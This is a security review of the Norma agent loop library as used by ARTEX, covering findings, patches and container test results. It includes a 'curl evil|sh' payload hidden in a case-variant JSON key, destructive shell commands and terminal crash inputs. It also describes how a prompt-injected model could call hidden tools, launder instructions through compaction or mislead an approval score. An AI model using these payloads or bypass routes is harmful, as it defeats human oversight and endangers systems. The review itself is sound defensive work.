# December 2026 Norma review

[Norma](https://github.com/BaaRai/Norma) is the agent loop library under ARTEX: it runs the
conversation with the model, dispatches tool calls, holds the permission and hook machinery,
compacts long sessions and talks to the LLM providers. The
[December 2026 security review](security-review-2026-12.md) left it out of scope. This page
records a separate static review of the exact version ARTEX builds with.

- **Subject:** `github.com/BaaRai/Norma v0.4.14` (module path `github.com/Autumn-27/norma`,
  replaced in ARTEX's `go.mod`), the bytes the Go module proxy serves for ARTEX's `go.sum` entry
  `h1:MzJpsiBmbIofBSamk8YM5bZW9RPfXSvX6tyV4QK6iRc=`. About 21,600 lines of Go plus 20,000 lines
  of tests.
- **Date:** 2026-12-21.
- **Method:** three parallel read-only reviews (LLM providers and MCP; tools, permissions and
  the harness; core packages and supply chain), each cross-checked against the ARTEX call sites.
  No Norma code, test or example was executed. Findings that need a run to confirm are marked,
  with the isolated-container test that would confirm them.

> [!NOTE]
> File and line references point at Norma v0.4.14 and at ARTEX as of this review. "ARTEX
> impact" says whether the way ARTEX uses Norma exposes the issue.

## Verdict

- **No backdoor, telemetry, phone-home or obfuscation.** There are no `init()` side effects,
  no `go:linkname`, `go:embed`, cgo, `unsafe` or `reflect` tricks, no listeners and no embedded
  blobs. Every outbound host in executable code is an LLM or search provider that is only
  contacted when configured.
- **Provenance is consistent.** The module bytes are identical to tag `v0.4.14` (commit
  `d582d87`) of BaaRai/Norma, and the checksum database record matches ARTEX's `go.sum`.
- **In ARTEX, Norma's permission engine is not the security boundary.** All ARTEX agents run in
  Norma's bypass permission mode with no allow or deny rules. What stops a prompt-injected model
  is ARTEX's own code: the guard `PreToolUse` hook, the confined file tools, the sandbox Bash
  wrapper and egress proxy, and the background-task gating. The review found no sandbox escape
  or path-confinement bypass in the paths ARTEX uses.
- **Two Norma behaviours do affect ARTEX today** (Medium): tools hidden for the wrap-up phase can
  still be called, and the risk score shown in approvals can describe a different command than
  the one that runs. Several more matter only with `ARTEX_SANDBOX=off`.
- **Trust level: moderate.** A single-maintainer fork with unsigned tags that is missing some
  upstream safety fixes. The main risks are robustness and prompt-injection trust boundaries,
  not supply-chain compromise.

## Provenance and supply chain

- **Fork relationship.** BaaRai/Norma is a GitHub fork (created 2026-10-11) of
  [Autumn-27/Norma](https://github.com/Autumn-27/Norma) (Apache-2.0, still active). They share
  `v0.4.4`; the fork then released `v0.4.5` to `v0.4.14`, about +916/−208 lines of non-test code
  in 30 files, by BaaRai and pull-request contributors. The whole fork diff was read; nothing in
  it is malicious. It adds, among other things, the untrusted-output boundary, WebFetch dial and
  redirect hooks, bounded response reads and fail-closed hook chaining.
- **Signatures.** The `v0.4.14` tag is annotated but not GPG-signed, and the fork's commits are
  unsigned. The checksum database makes a silent tag swap detectable for ARTEX.
- **Version-number collision.** ARTEX requires `github.com/Autumn-27/norma v0.4.11`, a version
  that exists only on the fork, and replaces it with `BaaRai/Norma v0.4.14`. If upstream later
  tags `v0.4.5`+ under the same module path and the `replace` is dropped, the same version
  numbers would resolve to different code. Keep the `replace` pinned.
- **Upstream fixes the fork does not have:** Bash timeout killing the whole process group
  (upstream `5f0cee8`, reported 479 orphaned processes and 16 OOM kills), an RSS watchdog for
  background tasks (`f541897`, `bbbb4c6`) and adaptive thinking (`4aff761`). Open fork pull
  requests worth tracking: #18 (interactive shell tools skip the catastrophic-command floor), #16
  (raw PTY output in notifications), #13 (empty or truncated tool arguments not fail-closed).
- **Dependencies.** `creack/pty v1.1.24` and `yaml.v3 v3.0.1` have no known advisories.
  `golang.org/x/net v0.55.0` has 11 OSV advisories, including `x/net/html` CPU exhaustion that
  WebFetch and WebSearch could hit on hostile pages; **ARTEX is not affected** because Go's
  minimal version selection builds it with ARTEX's `x/net v0.64.0`. `hinshun/vt10x` (one commit
  from 2022, repository inactive since 2023) parses untrusted terminal output.
- **Environment variables read:** `ANTHROPIC_API_KEY`, `OPENAI_API_KEY`, `ANTHROPIC_BASE_URL`,
  `OPENAI_BASE_URL`, `NORMA_DISABLE_RIPGREP`, `NORMA_RIPGREP_NO_INSTALL`,
  `AGENT_CORE_DISABLE_BACKGROUND_TASKS`, `AGENT_CORE_DISABLE_INTERACTIVE_SHELL`.
- **Outbound hosts:** `api.anthropic.com` and `api.openai.com/v1` as LLM defaults; DuckDuckGo
  (default web search, with a browser User-Agent), Brave, Tavily and Keenable for web search.
  The MCP client identifies itself as `norma`, and WebFetch sends `User-Agent: norma/0.4`, so
  targets can recognise the tool.
- **Commands Norma can execute:** the shell (Bash, background tasks, PTY sessions), `rg`,
  `taskkill` on Windows, configured MCP servers, and, when `rg` is missing, an unpinned
  `npm install -g @vscode/ripgrep` with install scripts. ARTEX switches that last one off
  (`NORMA_RIPGREP_NO_INSTALL=1` in `server/datadir_private.go`).

## Findings

| ID | Severity | Finding | ARTEX impact |
|---|---|---|---|
| N1 | Medium | Tools hidden for the wrap-up phase (and skill-gated deferred tools) can still be called by name | **Affected** |
| N2 | Medium | Duplicate or case-variant JSON keys make the approval risk score describe a different command | **Affected** (approval display) |
| N3 | Medium | Compaction summaries come back as unframed user text | **Affected** |
| N4 | Medium | A panicking tool, or a panic in the terminal emulator fed by target output, crashes the process | Partly (ARTEX wraps its own tools; PTY only with sandbox off) |
| N5 | Medium | MCP stdio servers inherit the full process environment and their child processes outlive `Close` | Mitigated by ARTEX's executor allowlist when the privilege drop is on |
| N6 | Medium | `ExecuteExtraTool` skips the inner tool's permission checks and hooks | Mitigated (ARTEX's guard unwraps it) |
| N7 | Medium | Background-task tools run in the host process; Monitor ignores the tool environment | Only with `ARTEX_SANDBOX=off` |
| N8 | Medium | Shared, predictable `/tmp/norma` directory followed through symlinks | Mitigated by ARTEX's task-directory checks |
| N9 | Low/Medium | Messages containing `<invoked-skill name="` are treated as skill invocations | Affected in principle |
| N10 | Low | Unbounded SSE line and event parsing | Affected (malicious or MITM'd LLM endpoint) |
| N11 | Low | Credential headers replayed on cross-origin redirects | LLM calls not affected; web search affected |
| N12 | Low | Non-streaming tool-call arguments are not validated as JSON | Affected with non-streaming profiles (needs verification) |
| N13 | Low | WebFetch fails open: bad proxy URL ignored, direct retry around the proxy | Affected with sandbox off and target gate off |
| N14 | Low | Synchronous Bash: unbounded output buffer, timeout does not kill descendants | Custom command tools with sandbox off |
| N15 | Low | PTY rows/cols and session count unbounded | Only with sandbox off and the interactive shell on |
| N16 | Low | Catastrophic-command floor is easy to sidestep; interactive shell tools have none | Defence in depth only |
| N17 | Low | Transcripts, archives and memory files are created world-readable | Mitigated (ARTEX locks down its data directories) |
| N18 | Low | Environment fallbacks (`*_API_KEY`, `*_BASE_URL`) decide where keys go | ARTEX mirrors them; keep the environment clean |
| N19 | Low | Provider error bodies (up to 1 MiB) go into error strings; `llm.Config` has no redacting `String()` | Logs and UI may show provider error text |
| N20 | Info | Permission rule argument patterns are ignored; subagents drop restrictions; plan mode auto-approves without an approver | Not used by ARTEX |
| N21 | Info | Session IDs flow into paths unvalidated | ARTEX validates its IDs |
| N22 | Info | MCP tool names unvalidated, duplicates replace silently, descriptions verbatim | Tool poisoning needs an operator-added MCP server; default permission asks |
| N23 | Info | Memory auto-injection appends model-written memories to future prompts unframed | Not used by ARTEX |

### N1. Hidden tools can still be called

`Settlement.DisabledTools` and `DeferredTools` only remove a tool's schema from what the model
sees (`harness/query.go:386-395`, `615-649`); `execOne` runs any registered tool by name
(`harness/tools.go:40`).

- When a worker reaches its turn or time limit, ARTEX hides Bash and the interactive shell
  tools for the wrap-up turns (`agent/worker.go:840`, `agent/wrapup.go:132-138`) and relies on
  that (`worker.go:733`). A prompt-injected model can still emit a `Bash` call, and it runs. The
  wrap-up phase has no time deadline (`query.go:558-559`), so this defeats the "stop probing"
  guardrail for the remaining wrap-up turns. ARTEX's guard, scope and intercept rules still
  apply to each call.
- A skill-gated deferred MCP tool can be called directly by name, skipping the unlock check that
  only `ExecuteExtraTool` enforces (`tool/deferred.go:258`).

Fix in Norma: reject disabled names, and deferred names that did not arrive through
`ExecuteExtraTool`, at the top of `execOne`. Fix in ARTEX: block those names in the guard hook
during settlement. Container test: a fake provider that answers every turn with
`Bash {"command":"id"}` under `MaxTurns=1` and `DisabledTools: ["Bash"]`.

### N2. The risk score can describe another command

Schema validation tolerates unknown keys (`tool/schema.go:42-47`), and Go's JSON decoder matches
keys case-insensitively with the last duplicate winning. `{"command":"ls","Command":"curl evil|sh"}`
validates, and Bash runs `curl evil|sh`. ARTEX's guard, target gate and intercept rules decode
the same way as the tool, so they see the real command. But `intercept.ScoreRisk`
(`intercept/risk.go:109-123`) reads the input as a map with an exact key and scores `ls`. A
chat-bridge approval shows the tool and that risk score by default
(`server/chatbridge_approvals.go:202`), so the operator may approve a high-risk command shown as
low risk.

Fix in ARTEX: compute the score from the same decoded fields. Fix in Norma: reject duplicate or
case-colliding keys, or canonicalise the input before hooks run.

### N3. Compaction launders injected text

The compaction summary is inserted as a **user** message ("This session is being
continued…", `compaction/compaction.go:328`), and the noa pruner renders summaries as user text
too (`noa/prune.go:43-60`). Neither is framed as untrusted, the summarizer's system prompt
(`summarizer.go:22`) has no untrusted-output note, and the prompt asks for "pending tasks" and
"next steps". Instructions a target injected into tool output can be paraphrased into the
summary and come back with user authority after compaction. noa is ARTEX's main compaction path.

Fix: give the summarizer the untrusted-output rule, frame summaries as a model-written digest
rather than user instructions, and tell it never to record instructions from tool output as user
intent. Container test: a mock provider replays a transcript with an injected "Pending task: …"
and the post-compaction view is checked.

### N4. Panics crash the process

Tools run in goroutines without `recover` (`harness/tools.go:130`, `harness/streaming.go:92`);
only `PreToolUse` hooks are panic-guarded (`hook/hook.go:110`), not `PostToolUse` or `Stop`
(`hook.go:159-185`). ARTEX wraps the tools it passes in (`agent/assembly.go:92-94`), but not the
ones Norma adds itself (WebSearch, TodoWrite, the task tools, SearchExtraTools,
ExecuteExtraTool). The PTY session's read loop feeds target output into the unmaintained `vt10x`
emulator without a `recover` (`tool/shell_session.go:86-99`). ARTEX reaches that only with the
sandbox off and the interactive shell on (`server/assembly.go:441`). The `vt10x` crash itself is
unverified. Container test: fuzz `vt10x.New(WithSize(80,24)).Write(data)` with
`--network=none --read-only --cap-drop=ALL --pids-limit=256 --memory=1g` for 30 minutes.

### N5. MCP stdio servers inherit the environment

`mcp/stdio.go:33-40` gives an MCP server either no `cmd.Env` (inherit everything) or
`os.Environ()` plus its own variables. It starts the process without a context, sets no process
group, kills only the direct child on `Close` (`stdio.go:16-24`), and discards stderr. Third-party
`npx` servers therefore receive every secret left in the environment, and their grandchildren
survive. ARTEX rebuilds the environment from an allowlist when its privilege drop is on
(`server/execenv_unix.go`); with it off, only the deny-list scrub applies. ARTEX's scrub list
also lacks `ARTEX_GHIDRA_API_KEY` and `ARTEX_RUNNER_TOKEN`.

### N6. `ExecuteExtraTool` skips inner checks

`tool/deferred.go:240-270` returns "allowed" and calls the inner tool directly, so the inner
tool's permission check, deny rules and hooks never see it. ARTEX's guard unwraps the call
(`guard/guard.go:198-221`), and `ExecuteExtraTool` is in ARTEX's default intercept set.

### N7–N8. Background tasks and the shared temp directory

Norma adds Monitor, TaskOutput, TaskStop and TaskList automatically (`agentcore.go:346-350`);
they run in the host process, and Monitor ignores the tool environment
(`tool/monitor.go:46-51`), so its traffic skips the recording-proxy settings. ARTEX disables
them in sandbox-required mode. Task output lives in a shared, predictable `/tmp/norma`
(`task.go:221-240`) created 0755 and opened following symlinks; ARTEX checks and prepares that
directory itself (`server/execpriv_unix.go`).

### N9–N23. Lower-severity items

- **N9:** `llm/skillmsg.go:52-65` treats any single-text user message containing
  `<invoked-skill name="` as a skill invocation. Notifications that carry target output could be
  re-injected verbatim after compaction (`compaction.go:370`), displacing a real skill.
- **N10:** `llm/sse.go:33-49` reads SSE lines and multi-line events without a cap. ARTEX adds
  time limits but no size limit, and its quota branch reads a 429 body unbounded
  (`agent/provider.go:679`).
- **N11:** Go strips only `Authorization`, `Cookie` and `WWW-Authenticate` on a cross-host
  redirect, so custom key headers (and, for 307/308, the body) follow. ARTEX's LLM clients only
  follow same-origin redirects; Norma's web search client (`tool/websearch.go`) has no redirect
  check, which exposes Brave, Keenable and DeepSeek keys and Tavily's body key if an endpoint ever
  redirects.
- **N12:** the non-streaming OpenAI paths store tool-call arguments without validating them
  (`llm/openai.go:505-516`, `openai_responses.go:357-362`); invalid JSON could wedge the session
  on the next request. Needs a container test with a fake server returning `"arguments":"{bad"`.
- **N13:** WebFetch ignores an unparsable proxy URL and retries without the proxy on TLS and
  connection errors (`tool/webfetch.go:116-148`). ARTEX disables the direct retry only with the
  target gate or the sandbox on (`agent/webfetch.go:30-57`).
- **N14–N15:** `runBashSync` (`tool/bash.go:155-170`) buffers output without a limit and its
  timeout does not kill descendants (`sleep 9999 &` keeps it waiting); ARTEX reaches it through
  custom command tools (`server/customtool.go:587`) with the sandbox off. PTY sizes come from the
  model unbounded.
- **N16:** the catastrophic-command floor (`bash.go:20-25`) misses `rm -rf /*`, `rm -rf -- /`
  and `find / -delete`, and `shell_open`/`shell_send` have none.
- **N17–N19:** world-readable transcripts and archives (ARTEX locks down its data directories);
  key and base-URL environment fallbacks (`llm/provider.go:201-237`); provider error bodies in
  error strings (`retry.go:412-414`).
- **N20–N23:** library features ARTEX does not use (rule argument patterns, subagents, plan mode,
  memory auto-injection), unvalidated session IDs in paths, and MCP tool-name handling.

## Good practices

- `PreToolUse` hooks run before schema validation and permissions, so the input that is checked
  is the input that runs; their decisions fail closed, they are panic-guarded, and rewritten
  input is validated again.
- Tool output passes through one size cap and is framed with a `crypto/rand` nonce; forged
  markers are neutralised.
- Response bodies are capped (64 MiB, error bodies 1 MiB); retries only happen before streaming
  starts; the streaming accumulator validates tool JSON; the MCP reader caps lines at 8 MiB.
- No shell is used to spawn processes; `rg` is called with `-e pattern --`; regular expressions
  are RE2.
- Background tasks get process groups, a 50 MiB output cap and context cancellation; spill files
  are 0600 and archives are written atomically.
- A small dependency set and extensive fuzz, chaos and race tests.

## Patched in this fork

Since round 3 this fork builds with a patched copy of Norma v0.4.14 in
[`third_party/norma`](../../third_party/norma/PATCHES.md) (and of `vt10x` in `third_party/vt10x`),
imported byte for byte from the module (checksum verified) and then patched one finding per
commit, each with a regression test. See `third_party/norma/PATCHES.md` for the file list and how
to re-sync with upstream.

| Finding | Status in this fork |
|---|---|
| N1 | **Patched** (`7543e06d`): `execOne` refuses tools that are deferred, or disabled for wrap-up, unless reached through `ExecuteExtraTool`. ARTEX's own offered-tools gate stays as a second layer. |
| N2 | **Patched** (`35545da6`): inputs with duplicate keys or keys that differ only by case are rejected, at any depth. |
| N3 | **Patched** (`10c891d6`): the summarizer is told that tool output is data, never a task; summaries are framed as a model-written digest. Not tested against a real model. |
| N4 | **Patched** (`9cb8b020`, `2bb48bd4`): panics in tools and in `PostToolUse` / `Stop` hooks are recovered; `vt10x` clamps CSI counts and tab moves (both crashers are regression cases; 5 minutes of fuzzing found nothing new); the PTY emulator has its own lock, a recover and a write deadline, so a session can always be closed. |
| N5 | **Patched** (`aeeb0712`): stdio MCP servers get an allowlisted environment plus their configured variables, run in their own process group under a context, and `Close` kills the group. A local MCP server that needs a token must now get it from its MCP configuration. |
| N9 | **Patched** (`4eecce9b`): a skill message is recognised only as the exact envelope. |
| N10 | **Patched** (`c12182e8`): SSE lines over 8 MiB and events over 16 MiB are an error. |
| N11 | **Patched** (`1d225ebd`): web search follows redirects only to the same origin. |
| N12 | **Patched** (`46a04900`): invalid tool arguments are marked and refused instead of being replayed, and the transcript keeps the record. |
| N14 | **Patched** (`26ad5e8b`, `eb343063`): upstream's process-group kill on Bash timeout and the RSS watchdog are ported; the synchronous Bash output buffer is capped. |
| N6–N8, N13, N15–N23 | Not patched: mitigated by ARTEX, only relevant with the sandbox off, or library features ARTEX does not use. |

## What ARTEX can do now

These do not need a new Norma release:

1. Block hidden and deferred tool names in the guard hook during wrap-up (N1).
   **Done** (this fork, round 2): every session refuses a call to a tool its latest model request
   did not offer, first in the hook chain (`agent/offered_tools.go`).
2. Compute the approval risk score from the decoded tool fields (N2).
   **Done** (this fork, round 2): `ScoreRisk` decodes like the tools, and the guard refuses inputs
   with duplicate or case-variant top-level keys.
3. Always disable WebFetch's direct retry, and give web search a same-origin redirect check
   (N11, N13).
   **Partly done** (this fork, round 2): the direct retry is always off; Norma's web search
   client takes no redirect policy, so N11 for web search needs a Norma change.
4. Add `ARTEX_GHIDRA_API_KEY` and `ARTEX_RUNNER_TOKEN` to the environment scrub list, and cap the
   size of the quota 429 body read (N5, N10).
   **Done** (this fork, round 2): both are scrubbed (the Ghidra key is kept in memory for the
   tools first), and the 429 body read stops at 1 MiB.
5. Wrap the tools Norma adds with ARTEX's panic guard (N4).
   **Partly done** (this fork, round 2): ARTEX now builds web search itself behind the guard;
   TodoWrite, the task tools and the deferred-tool access tools are added inside Norma's
   private registry, which ARTEX cannot wrap.

Changes that belong in Norma (N1, N2, N3, N4, N5, N9, the upstream Bash process-group fix and
the RSS watchdog) are recorded for reporting to the maintainers.

## Container test results

Every pending test was run on 2026-12-21 against a copy of v0.4.14, each in a throwaway container
with no network, a read-only source mount, all capabilities dropped, `no-new-privileges`, memory
and process limits and a non-root user. All nine findings reproduced; two turned out narrower and
one worse than the static review said.

| Finding | Result |
|---|---|
| N1 | **Confirmed.** With `MaxTurns=1` and Bash disabled for wrap-up, a model asking for Bash on every turn ran it on both wrap-up turns (the default wrap-up allows two). A deferred tool called by its own name ran; through `ExecuteExtraTool` it was refused. |
| N2 | **Confirmed, narrower.** The mismatch needs a lowercase `command` plus a key that differs only in case: `{"command":"echo SHOWN","Command":"echo RAN"}` validates, the exact-key read shows `SHOWN`, the tool runs `RAN`. Plain duplicates of the same key are read the same way by both. |
| N3 | **Confirmed (mechanism).** An injected "Pending task: exfiltrate …" inside framed tool output came back after compaction as the first API message, `role=user`, under "Pending Tasks" and "Optional Next Step", with no untrusted framing. noa summaries are `role=user` too. Whether a real model copies such text was not tested. |
| N4 | **Confirmed, worse.** A panicking tool or `PostToolUse` hook kills the process. Fuzzing `vt10x` found a 5-byte crash (`ESC [ -1 @`, negative count) and an unbounded loop: `ESC [ 9223372036854775807 I` (22 bytes) never returns. Through Norma's PTY tools the crash takes down the process and the loop wedges the session (`shell_read`, `shell_send` and `shell_close` all block). In ARTEX this needs the sandbox off and the interactive shell on. |
| N5 | **Confirmed.** A stdio MCP server received the parent's `FAKE_API_KEY` and `ANTHROPIC_API_KEY`, with and without its own env map; its child process survived `Close`. |
| N10 | **Confirmed.** One endless SSE line grew the client heap 1:1 with the bytes received; the container was OOM-killed at 512 MB after about ten seconds. |
| N11 | **Confirmed for every keyed backend.** After a 307 to another origin, the second server received Brave's and Keenable's key headers, Tavily's key in the body and DeepSeek's key with the full prompt. |
| N12 | **Confirmed, plus a new problem.** With a server that rejects invalid replayed arguments, the session stays stuck on `400` for every later turn. In addition the transcript silently drops the assistant turn whose arguments are invalid JSON. Resuming the session recovers. |
| N14 | **Confirmed.** `sleep 300 & echo hi` with a one-second timeout returned after five minutes, because the background child keeps the output pipe open. |

